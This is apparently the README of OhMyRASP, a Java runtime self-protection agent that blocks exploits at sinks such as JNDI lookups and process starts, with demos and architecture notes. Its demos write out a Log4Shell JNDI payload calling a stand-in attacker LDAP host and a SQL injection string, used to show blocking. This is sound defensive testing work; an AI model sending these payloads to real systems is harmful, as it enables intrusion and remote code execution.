# OhMyRASP

OhMyRASP is a Java agent that stops an exploit at the method that the exploit has to call. That method is the sink. `ProcessBuilder.start`, `InitialContext.lookup`, `Statement.execute`, and `ObjectInputStream.resolveClass` are sinks.

A filter in front of the application sees the request bytes. It cannot see what the application does with them. The agent runs inside the JVM, so it reads the argument that the application passes to the sink. It judges the call on these kinds of evidence.

- **Taint inference.** Request input appears in the argument, so the agent infers that the attacker controls part of the argument. A short input such as `id` or `or` matches only as a whole word, so it does not match inside `grid` or `order`. The match also covers the URL-decoded, Unicode-unescaped, HTML-entity-decoded, and Base64-decoded forms of the input. Except for MyBatis mapper SQL, the agent does not follow data through the application.
- **Syntactic confinement.** Input that the application copies into SQL text is safe only inside one literal. The agent flags a statement when request input supplies SQL structure outside a quoted literal.
- **Call stack.** The frames above the sink show how the call got there. The agent treats a process start under the frames of an OGNL or SpEL expression engine as an exploit. The builds for Java 8, 11, and 17 do the same under a deserializer frame.
- **The argument alone.** Some arguments are exploits without a request. Examples are a class on the agent's deserialization list, a remote JNDI name such as `ldap://host/name`, and a reverse-shell command. In `block` mode the agent blocks these calls outside an HTTP request too.

A blocking rule stops the call when the agent runs in `block` mode. A rule that only logs records the finding and lets the call run. `monitor` mode does the same for every rule.

The repository replays real exploits to test the rules. Each script under [`java-agent/acceptance/vulhub/`](java-agent/acceptance/vulhub/) runs an exploit against two [Vulhub](https://github.com/vulhub/vulhub) containers. One container has no agent, and the exploit must work there. In the other container the agent must block the exploit. The setup-boundary scripts for Confluence and Jira are the exceptions. [`docs/development/vulhub-coverage.md`](docs/development/vulhub-coverage.md) lists every Java target in the audited Vulhub snapshot with its evidence. For false positives, [`java-agent/scripts/FpReport.java`](java-agent/scripts/FpReport.java) feeds benign inputs to the detectors. The `benign-app-replay` probe sends ordinary traffic through a servlet application with the agent in `block` mode.

One file, `ohmyrasp-agent-all.jar`, holds a separate build of the agent for each of JDK 8, 11, 17, and 21 or later. The JAR starts the build that fits the JVM. The agent contains no script engine. It opens no connection to another host. By default it appends events to `/tmp/ohmyrasp-events.jsonl`. `ohmyrasp-daemon`, a Rust process on the same host, reads that file. The daemon sets the mode to `off`, `monitor`, or `block` without a JVM restart. The control plane is a Go API and a web console that you host yourself. When you connect the daemon to the control plane, the daemon uploads the detections and pulls policy. Use the control plane to roll out policy. The web console shows the detections from every connected JVM.

Read [the trade-offs and limits](#when-to-use-ohmyrasp) before you deploy the agent.

[![CI](https://github.com/xuing/oh-my-rasp/actions/workflows/control.yml/badge.svg)](https://github.com/xuing/oh-my-rasp/actions/workflows/control.yml)
[![Release](https://img.shields.io/github/v/release/xuing/oh-my-rasp?include_prereleases)](https://github.com/xuing/oh-my-rasp/releases)
[![License](https://img.shields.io/badge/license-Apache--2.0-blue.svg)](LICENSE)
[![Java agents](https://img.shields.io/badge/Java-8%20%7C%2011%20%7C%2017%20%7C%2021%2B-ED8B00?logo=openjdk&logoColor=white)](java-agent/)
[![Exploit scenarios](https://img.shields.io/badge/exploit_replay-Vulhub-success)](docs/development/vulhub-coverage.md)

**Languages:** English | [简体中文](README.zh-CN.md)

![The Threats page of the OhMyRASP web console](docs/images/console-threats.png)

The web console lists the attacks that the agent detected in the demo application.

## See the agent block an attack

### Block Log4Shell without a build

This section attaches the released agent JAR to a Solr container that has a vulnerable Log4j. The vulnerability is Log4Shell, CVE-2021-44228. You send a Log4Shell request. Then you read the block event in the container log. You need Docker, `curl`, and a POSIX shell.

1. Download the agent JAR from the latest release.

```bash
curl -fsSLO https://github.com/xuing/oh-my-rasp/releases/latest/download/ohmyrasp-agent-all.jar
```

The file `ohmyrasp-agent-all.jar` is now in the current directory.

2. Start Solr from the [Vulhub](https://github.com/vulhub/vulhub) image with the agent attached.

```bash
docker run -d --name ohmyrasp-solr -p 8983:8983 \
	-v "$PWD/ohmyrasp-agent-all.jar:/opt/ohmyrasp/ohmyrasp-agent-all.jar:ro" \
	-e SOLR_OPTS="-javaagent:/opt/ohmyrasp/ohmyrasp-agent-all.jar -Dohmyrasp.standalone=true" \
	vulhub/solr:8.11.0
```

Docker prints the container ID. `-Dohmyrasp.standalone=true` selects [standalone mode](docs/agent.md#operating-modes), which blocks and writes events to `stderr`.

3. Wait until Solr answers.

```bash
until curl -sf -o /dev/null "http://localhost:8983/solr/admin/info/system"; do sleep 2; done
```

The command prints nothing. It returns when Solr is ready, after about half a minute.

4. Send the Log4Shell request. The request tells Log4j to look up a name on an LDAP server that the attacker chooses.

```bash
curl -s -o /dev/null -w '%{http_code}\n' -G "http://localhost:8983/solr/admin/cores" \
	--data-urlencode 'action=${jndi:ldap://attacker.example:1389/Exploit}'
```

`curl` prints `400`. Solr rejects the unknown action with or without the agent, so the status does not show the block.

5. Read the block events in the container log.

```bash
docker logs ohmyrasp-solr 2>&1 | grep ohmyrasp-detection
```

You see more than one line like this line, because Log4j resolves the name more than once for one request.

```json
{"event":"ohmyrasp-detection","timestamp":1796465024417,"hook":"InitialContext.lookup","algorithm":"java8_jndi_remote_lookup","action":"block","confidence":92,"message":"Remote JNDI lookup reached a Java 8 naming sink","details":{"lookup":"ldap://attacker.example:1389/Exploit","decision_basis":"url_scheme_selection"}}
```

6. Remove the container.

```bash
docker rm -f ohmyrasp-solr
```

Docker prints `ohmyrasp-solr`.

To see Log4j connect out from a container that has no agent, run [`java-agent/acceptance/vulhub/log4j/solr-java8.sh`](java-agent/acceptance/vulhub/log4j/solr-java8.sh). The script sends the request to that container and records the connection on a listener.

### Run the demo with the daemon console

You start two containers. One container runs a Tomcat 11 application that is vulnerable on purpose. The demo attaches the agent to the application, and the agent starts in `block` mode on a fresh volume. The other container runs `ohmyrasp-daemon`. You attack the application. Then you open the daemon console. Docker builds the agent, the application, and the daemon from source. The first build takes a few minutes.

Run these commands from a clone of this repository.

```bash
cd java-agent
docker compose -f docker-compose.daemon.yml up -d --build --wait

# Send a SQL injection payload
curl -i -G --data-urlencode "value=' OR '1'='1" "http://localhost:18090/rasp/sql"
# -> HTTP/1.1 302 redirecting to /rasp/blocked?hook=sql&algorithm=sql_userinput&message=SQL+query+structure+appears+altered+by+request+input

# Query recent attack events from the daemon API
curl -s "http://localhost:7070/api/events?limit=5"
```

Open `http://localhost:7070` in a browser. The daemon console shows the attack log, a switch for the mode, and switches for the detection algorithms that fired most often. The **Business latency impact** panel shows percentiles of the time that single hook calls took. The samples come from live traffic, including the demo's health check.

![The daemon console after a run of attacks and benign requests](docs/images/daemon-console.png)

> The demo app uses port `18090`, which is also the control-plane API port. Set `OHMYRASP_DEMO_PORT` if you run both together.

> The mode lives in `control.json` on the demo's volume and survives restarts. If the attack returns `200 rows=1` instead of `302`, the volume still holds `monitor` from an earlier run or a console switch: reset it with `docker compose -f docker-compose.daemon.yml down -v`.

For a side-by-side baseline vs. protected comparison across Tomcat 9, 10, and 11, see [docs/getting-started.md](docs/getting-started.md).

## When to use OhMyRASP

OhMyRASP fits self-hosted Java services on JDK 8–25 LTS (and intermediate JDK 11+ releases) where you want sink-level blocking inside the JVM, optionally backed by host-daemon telemetry and a centralized policy console, or deployed daemonless via shirudo.

**Trade-offs and limits:**

- **Taint inference, not taint tracking:** Sinks correlate arguments against `ThreadLocal<RequestContext>` request parameters via substring matching and inspect live call stacks. Arbitrary multi-hop string transformations or async executor boundaries without HTTP context are outside taint correlation unless covered by a stack or sink rule.
- **JVM-process trust boundary:** A `-javaagent` runs inside the JVM it protects. `root` or the JVM-launching user can omit `-javaagent` or override environment variables unless you deploy signed shirudo JARs (`lock_config=true`) alongside kernel enforcement (such as shirudo BPF upatches).
- **Pre-release status:** OhMyRASP is experimental pre-1.0 software. APIs, policy schemas, and packaging formats may change before `1.0`.

## By the numbers

All Java/JVM vulnerabilities in upstream [Vulhub](https://github.com/vulhub/vulhub) achieve **100% coverage and full real-container acceptance verification (zero false negatives, zero false positives)** — see the full matrix in [vulhub-coverage.md](docs/development/vulhub-coverage.md). Every hook, detector, and Vulhub replay script lives in this repository and runs in CI.

<!-- BEGIN GENERATED metrics (java-agent/scripts/gen-detection-coverage.py) — do not edit between markers -->
| Metric | Value | Source |
|---|---|---|
| Instrumented sink families | 36 ASM hook modules (`agents/java21`); 25 ASM transformers per backport (`agents/java8`, `agents/java11`, `agents/java17`) | [DETECTION-COVERAGE.md](java-agent/docs/DETECTION-COVERAGE.md) |
| Detection engine | 63 detector capabilities, 191 algorithm signatures asserted in acceptance scripts (all catalog rule ids wired) | [DETECTION-COVERAGE.md](java-agent/docs/DETECTION-COVERAGE.md) |
| Exploit replay suite | 139 scenarios across 53 [Vulhub](https://github.com/vulhub/vulhub) roots (130 CVEs tracked) | [vulhub-coverage.md](docs/development/vulhub-coverage.md) |
| Benign corpus precision | `0 / 416` false positives across 33 categories | [FALSE-POSITIVE-REPORT.md](java-agent/docs/FALSE-POSITIVE-REPORT.md) |
| Supported JVMs | Builds for JDK 8, 11, 17, and a shared JDK 21/25 build (`javax.servlet` & `jakarta.servlet`) | [docs/agent.md](docs/agent.md) |
<!-- END GENERATED metrics -->

**Verified CVEs and exploit classes blocked:**
- **OpenJDK Base64 AVX-512 tail-underflow (Java2Shell / Java4Shell, CVE-2026-114938)** across JDK 8–25
- **JNDI & Deserialization:** Log4Shell (CVE-2021-44228), Fastjson `autoType` and [1.2.83 `getResourceAsStream`](https://github.com/midisec/fastjson-1.2.83-gadget-rce), Shiro `rememberMe` (CVE-2016-4437), ActiveMQ OpenWire (CVE-2023-46604), XStream, WebLogic XMLDecoder
- **Expression & Template RCE:** Struts2 OGNL advisories (S2-001 and later), Spring4Shell (CVE-2022-22965), Spring Cloud Gateway SpEL (CVE-2022-22947), GeoServer (CVE-2024-36401), DataEase (2024–2025)
- **Servlet, File & SQL:** Tomcat Ghostcat (CVE-2020-1938), Shiro/GlassFish/Jetty path confusion, standalone & driver-wide JDBC `Statement` SQLi

## How detection works

OhMyRASP intercepts execution inside JDK sinks rather than matching regexes on HTTP payloads at a proxy:

- **Token-boundary, multi-representation input correlation:** Sink detectors correlate suspect arguments against live HTTP request parameters and bodies through shared [`InputCorrelation`](java-agent/shared/src/main/java/io/ohmyrasp/agent/http/InputCorrelation.java), enforcing word boundaries on short alphanumeric tokens (`id`, `or`, `in`, `10`) to prevent substring collisions while decoding bounded URL, Unicode, HTML-entity, and printable Base64 transforms.
- **Hot-updatable declarative rules & continuous CVE/FP loop:** Operators can push zero-day declarative rules (`arg`, lazy `stack`, `request.*` predicates, defaulting to `log`) via `control.json` (`custom_rules`) or cloud policies with zero allocation when inactive, export redacted regression cases from the control plane or host daemon into [`scripts/import_feedback.py`](scripts/import_feedback.py), and verify updates through the real-JVM `benign-app-replay` probe and [`scripts/cve_loop.py`](scripts/cve_loop.py).
- **Call-stack classification:** At sinks such as `ProcessBuilder.start`, the agent inspects live stack frames to distinguish Struts2 OGNL, Spring SpEL, MVEL, Groovy, and XStream gadget chains from normal application calls.
- **Six-form path confusion decoding:** Incoming URIs are normalized simultaneously across raw, single-decoded, double-decoded, low-byte Unicode, overlong UTF-8, and lenient percent forms to catch traversal mismatches without per-framework rules.
- **Cryptographic token checks:** Default-secret JWTs are verified by real HMAC execution, and Shiro `rememberMe` cookies are decrypted under known default keys to check for Java serialization magic bytes.
- **Zero-allocation Java2Shell guard (CVE-2026-114938):** Instruments `java.util.Base64$Decoder.decode0` with a pure arithmetic boundary check (`length >= 65`, `1 <= (length & 63) <= 3`, `1 <= padding <= 2`, `padding <= remainder`, strict Base64 alphabet, `!isMIME`) before the native x86-64 AVX-512 stub can write out of bounds. Fires even outside HTTP requests and logs metadata only.
- **Fastjson 1.2.83 class-resource boundary:** Hooks `ClassLoader.getResourceAsStream` inside `ParserConfig.checkAutoType` to block remote (`http(s)://`, `jar:http(s)://`) and `jar:file:/proc/self/fd/` gadgets while keeping normal classpath and Spring Boot `jar:nested:` loads quiet.
- **Same block scope on every Java version:** Every agent line decides the same way whether a finding is inside an HTTP request, including work a request handed to another thread, and what it shows outside one. A finding whose argument is the exploit itself (a remote JNDI name, a gadget class in a stream) blocks everywhere in block mode; the rest, a remote class, a remote DTD and the cloud metadata address included, blocks outside a request by default, except a cloud provider's own credential client reading instance metadata, which is logged. Setting `outside_request` to `log` (on the console's Protection page per application or environment, on the host console, or baked into a standalone JAR) records those findings and lets the operation run. [Outside an HTTP request](docs/detection.md#outside-an-http-request)
- **Non-blocking hot path:** Findings queue asynchronously to a local NDJSON spool (`stderr` in shirudo standalone mode). Runtime mode switches (`off` / `monitor` / `block`) apply without restarting the JVM.

Full specification: [docs/detection.md](docs/detection.md).

## Quick Start

### Option A: Download pre-built artifacts

Each release on [GitHub Releases](https://github.com/xuing/oh-my-rasp/releases) publishes the universal agent JAR `ohmyrasp-agent-all.jar` (start here) and the per-line standard Java agent JARs, the universal shirudo upatch JAR `ohmyrasp.jar` and the per-line standalone shirudo upatch JARs and Shirudo bundle, the Rust daemon tarball, the Helm chart archive, and `SHA256SUMS.txt`; the full asset list is in the [release runbook](docs/runbooks/release.md).

Container images (`ghcr.io/xuing/control-api`, `ghcr.io/xuing/control-web`) and the OCI Helm chart (`oci://ghcr.io/xuing/charts/ohmyrasp-control`) are published alongside the release assets. Verify checksums and GitHub artifact attestations before deploying:

```bash
VERSION="<version>"   # the release you downloaded, without the leading v
sha256sum -c SHA256SUMS.txt
gh attestation verify "ohmyrasp-shirudo-upatches-${VERSION}.tar.gz" -R xuing/oh-my-rasp
gh attestation verify "ohmyrasp-control-${VERSION}.tgz" -R xuing/oh-my-rasp
```

### Option B: Build the agent locally (Docker only)

```bash
cd java-agent
GRADLE_IMAGE="$(awk '$1 == "FROM" && $2 ~ /^gradle:/ { print $2; exit }' Dockerfile)"
docker run --rm -u "$(id -u):$(id -g)" -e GRADLE_USER_HOME=/tmp/gradle-home \
  -v "$PWD":/workspace -w /workspace "$GRADLE_IMAGE" \
  gradle --no-daemon :agents:all:agentAllJar
# -> agents/all/build/libs/ohmyrasp-agent-all.jar
```

`ohmyrasp-agent-all.jar` runs on Java 8 to 25. Use `:agents:java21:agentJava21Jar` for a JAR that holds only the Java 21 and later line, `:agents:java8:agentJava8Jar`, `:agents:java11:agentJava11Jar`, or `:agents:java17:agentJava17Jar` for one earlier line, `:agents:all:shirudoUpatchJar` for the universal daemonless shirudo JAR (`ohmyrasp.jar`), or `:agents:java21:shirudoUpatchJar` (and the matching `java8`/`java11`/`java17` project) for a per-line one.

### Attach to an application

Standalone (no control plane; works on JDK 8 and JDK 11+):

```bash
java -javaagent:/opt/ohmyrasp/ohmyrasp-agent-all.jar \
     -Dohmyrasp.mode=monitor \
     -Dohmyrasp.log=/var/log/ohmyrasp/events.jsonl \
     -jar your-app.jar
```

With the full self-hosted control plane:

```bash
cp .env.example .env
# Fill empty secrets in .env (e.g. openssl rand -hex 18)
docker compose --env-file .env -f docker-compose.yml up -d --build
```

| Service | Default URL |
|---|---|
| Web console | `http://<host>:18091` |
| Control API | `http://<host>:18090` |
| Grafana / Prometheus / Alertmanager | `:13000` / `:19090` / `:19093` |
| ClickHouse HTTP | `http://<host>:18123` |

Sign in as `admin@ohmyrasp.local` with `OHMYRASP_BOOTSTRAP_ADMIN_PASSWORD`, create an application and an environment for it to obtain `app_id`, `app_secret`, and `environment_id`, then start the [host daemon](daemon/README.md) alongside your JVM (both default to `/tmp/ohmyrasp-events.jsonl` and `/tmp/ohmyrasp-control.json`):

```bash
# 1. Start the host daemon (handles registration, policy sync, offline buffering, and event upload)
OHMYRASP_APP_ID=<app-id> \
OHMYRASP_APP_SECRET=<secret> \
OHMYRASP_ENVIRONMENT_ID=<env-id> \
ohmyrasp-daemon --backend-url http://<host>:18090 --default-mode block

# 2. Start your JVM (works on JDK 8 and JDK 11+)
java -javaagent:/opt/ohmyrasp/ohmyrasp-agent-all.jar \
     -Dohmyrasp.log=/tmp/ohmyrasp-events.jsonl \
     -jar your-app.jar
```

Full walkthrough: [docs/getting-started.md](docs/getting-started.md).

### Optional semantic decision model

The semantic decision model is an optional detector. It is off by default. When you turn it on, the agent can send a case to an external model provider and act on the verdict. A case is an input that no built-in rule matched, or a finding of a built-in rule. By default, the agent sends an unmatched input only when a local pre-filter finds the input suspicious. `ohmyrasp-daemon` sends the request, so the JVM never connects to the model provider and never holds the provider's API key. While the detector is off, its cost at each sink is one read of a volatile field. [docs/decision-model.md](docs/decision-model.md) describes how the detector works and how to configure it.

## Shirudo Java upatch packages

[shirudo](https://github.com/shirudo-dev/shirudo) is an eBPF-based security platform with a pull-based, signed deployment model. A Java upatch is a signed shirudo package that carries a JAR. A JVM loads that JAR as a Java agent. OhMyRASP ships as Java upatch packages in [`deploy/shirudo/`](deploy/shirudo/README.md).

Install the `ohmyrasp` package. A JVM on Java 8, or on Java 11 or later, that loads the package JAR starts the agent build that fits its Java version. On another Java version the JVM starts without protection. That JVM writes one JSON line to `stderr` that gives the reason. The package JARs do not need `ohmyrasp-daemon`. The signed JAR carries the mode, and the default mode is `block`. `OHMYRASP_MODE` and a control file cannot change the mode. By default the JAR starts no control-file poller and no log-file writer thread. Detections go to the JVM's `stderr` as JSON lines unless a log override names a file.

Download the pre-built JARs and the package bundle from [GitHub Releases](https://github.com/xuing/oh-my-rasp/releases). [deploy/shirudo/README.md](deploy/shirudo/README.md) says which JVMs load the package. It also covers the per-version packages, signing, verification, the advisories that the `ohmyrasp` package lists, and the limits.

## Architecture

![OhMyRASP Architecture](docs/images/architecture.svg)

| Component | Stack | Role |
|---|---|---|
| `java-agent/` | Java 8/11/17/21+, ASM (shaded) | In-JVM sink hooks, detection engine, NDJSON spool, shirudo standalone JARs |
| `daemon/` | Rust (edition 2024) | Tails agent spools, forwards events, serves local live console, injects agents |
| `api/` | Go, OpenAPI 3.1 | RBAC, app/fleet inventory, policy rollout/canary/rollback, telemetry ingestion |
| `console/` | React, Vite, TypeScript, Tailwind CSS | Fleet dashboards, threat triage, policy editor, latency & posture views (EN/中文/日本語) |
| `deploy/` | Helm, Compose, shirudo | Kubernetes Helm chart, observability assets, [shirudo Java upatch packages](deploy/shirudo/README.md) |

More detail: [docs/architecture.md](docs/architecture.md).

## Development & Documentation

Use the layered test runner (`scripts/test-suite.py` / `Makefile`) for quick local verification, while heavy multi-container suites run sharded in nightly CI (`.github/workflows/vulhub-nightly.yml`) or on demand with external image-archive caching (`OHMYRASP_CACHE_DIR`):

```bash
# Fast local verification (parallel across docs, daemon, cached API, console build, and all Java agent lines + benign FP check)
make test-fast            # or: make test-changed

# Standard pre-merge regression (+ Playwright E2E, Helm/observability, rule-cases; add --with-vulhub-smoke via make test-smoke)
make test-standard
make test-smoke

# Full acceptance (all JDK probes, Tomcat runtime matrix, and all Vulhub Java targets with external image cache + root disk cleanup)
OHMYRASP_CACHE_DIR=/path/to/large-disk/oh-my-rasp make test-full
```

Component-level commands:

```bash
# Go control plane
GO_IMAGE="$(awk '$1 == "FROM" && $2 ~ /^golang:/ { print $2; exit }' api/Dockerfile)"
docker run --rm -v "$PWD/api":/src -w /src "$GO_IMAGE" go test ./...

# Web console
(cd console && npm ci && npm run build && npm test)

# Rust daemon
(cd daemon && cargo test --locked)

# Java agent unit tests + Vulhub Docker acceptance suite
GRADLE_IMAGE="$(awk '$1 == "FROM" && $2 ~ /^gradle:/ { print $2; exit }' java-agent/Dockerfile)"
docker run --rm -v "$PWD/java-agent":/workspace -w /workspace "$GRADLE_IMAGE" \
  gradle --no-daemon :agents:java21:check
(cd java-agent && bash acceptance/runtime/java25.sh)

# Shirudo upatch Beefile/JAR checks + Temurin 8/11/17/21/25 smoke tests
./deploy/shirudo/build-all.sh --jar-only
./deploy/shirudo/verify-shirudo-upatch.sh
./deploy/shirudo/smoke-test.sh
```

- [Documentation index](docs/README.md) · [Getting started](docs/getting-started.md) · [Architecture](docs/architecture.md) · [Detection engine](docs/detection.md)
- [Java agent](docs/agent.md) · [Shirudo upatch packages](deploy/shirudo/README.md) · [Console](docs/console.md) · [API reference](docs/api-reference.md)
- [Operations runbooks](docs/runbooks/) · [Algorithm coverage](docs/development/algorithm-coverage.md) · [Vulhub coverage](docs/development/vulhub-coverage.md)
- [Contributing](CONTRIBUTING.md) · [Changelog](CHANGELOG.md) · [Security policy](SECURITY.md) (detection bypasses are explicitly in scope)

## Acknowledgements

Built on [ASM](https://asm.ow2.io/) for bytecode instrumentation, informed by [OpenRASP](https://github.com/baidu/openrasp), validated against [Vulhub](https://github.com/vulhub/vulhub), and packaged for [shirudo](https://github.com/shirudo-dev/shirudo).

## License

Apache License 2.0. See [LICENSE](LICENSE).
